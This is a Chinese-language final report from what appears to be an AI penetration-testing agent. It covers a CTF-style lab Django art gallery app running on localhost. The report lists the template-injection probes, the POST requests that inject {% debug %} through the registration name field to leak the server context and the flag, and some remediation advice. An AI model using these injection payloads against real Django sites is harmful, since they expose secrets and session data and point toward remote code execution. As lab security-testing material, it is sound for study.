# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 渗透结果\n\n**Flag**: `flag{98d2361b-f883-4daa-93f7-cb5c91a32c69}`\n\n### 目标识别\n- `http://127.0.0.1:32934/` — Art Gallery，`Server: WSGIServer/0.2 CPython/3.9.2`\n- `DEBUG=True`，404 页泄露 URLconf `ssti_debug_art_gallery.urls`，路由为 `accounts/`、根路径、静态目录\n- 功能面：`/accounts/register/step1 → step2 → step3`、`/accounts/login`\n\n### 漏洞：Django 模板注入（SSTI）\n注入点在注册 `name` 字段，被服务端当作**模板源码**渲染，sink 为 step3 页面：\n\n```html\n\u003cscript\u003ealert(\"Hello {{ name }}. Just Now up to 50% OFF \")\u003c/script\u003e\n```\n\n单变量对照实验（均走完 step1→step2 后读 step3 页面）：\n\n| name 输入 | step3 渲染结果 | 结论 |\n|---|---|---|\n| `artfan03` | `Hello artfan03.` | 基线 |\n| `{{7}}` | `Hello 7.` | 变量表达式执行 |\n| `{{7|add:1}}` | `Hello 8.` | 过滤器执行 |\n| `a{%if 1%}X{%endif%}b` | `Hello aXb.` | 语句标签执行 |\n| `a{{` | `Hello a{{.` | 语法不完整时回落原文 |\n\n### 利用过程\n1. `POST /accounts/register/step1/` `name={% debug %}\u0026password=Passw0rd12345` → 302，取 `Set-Cookie: sessionid`\n2. `POST /accounts/register/step2/` `email=dbg@example.com`（带该 `sessionid`）→ 302 `/accounts/register/step3/`\n3. step3 返回 111470 字节，脚本段被替换为 **完整 DEBUG 上下文**，其中 context 变量直接暴露：\n\n```\n{'flag': '\"flag{98d2361b-f883-4daa-93f7-cb5c91a32c69}\"'}\n```\n\n同时泄露 `request`、`csrf_token`、`perms`、`sys.modules` 全量清单（`/app/manage.py`、`accounts` 模块、`MySQLdb` 等），具备进一步从 `settings`/模块链构造 RCE 的条件。\n\n### 风险落档\n已上报风险库：`[HIGH] Django Template Injection (SSTI) in registration name field`（type=ssti，risk_hash `771e5a96036c0c185ea666113e3ab760`），附带该次验证的完整请求/响应报文。\n\n### 修复建议\n- 用户输入只作为模板**变量值**传入（`{{ name }}`），禁止用其拼接模板源码再 `Template()/render_to_string()`\n- 生产环境关闭 `DEBUG`\n- step3 渲染处启用自动转义，避免 `alert(\"Hello {{ name }}\")` 形式的字符串拼接","identifier":"deliver_flag_summary"}
```

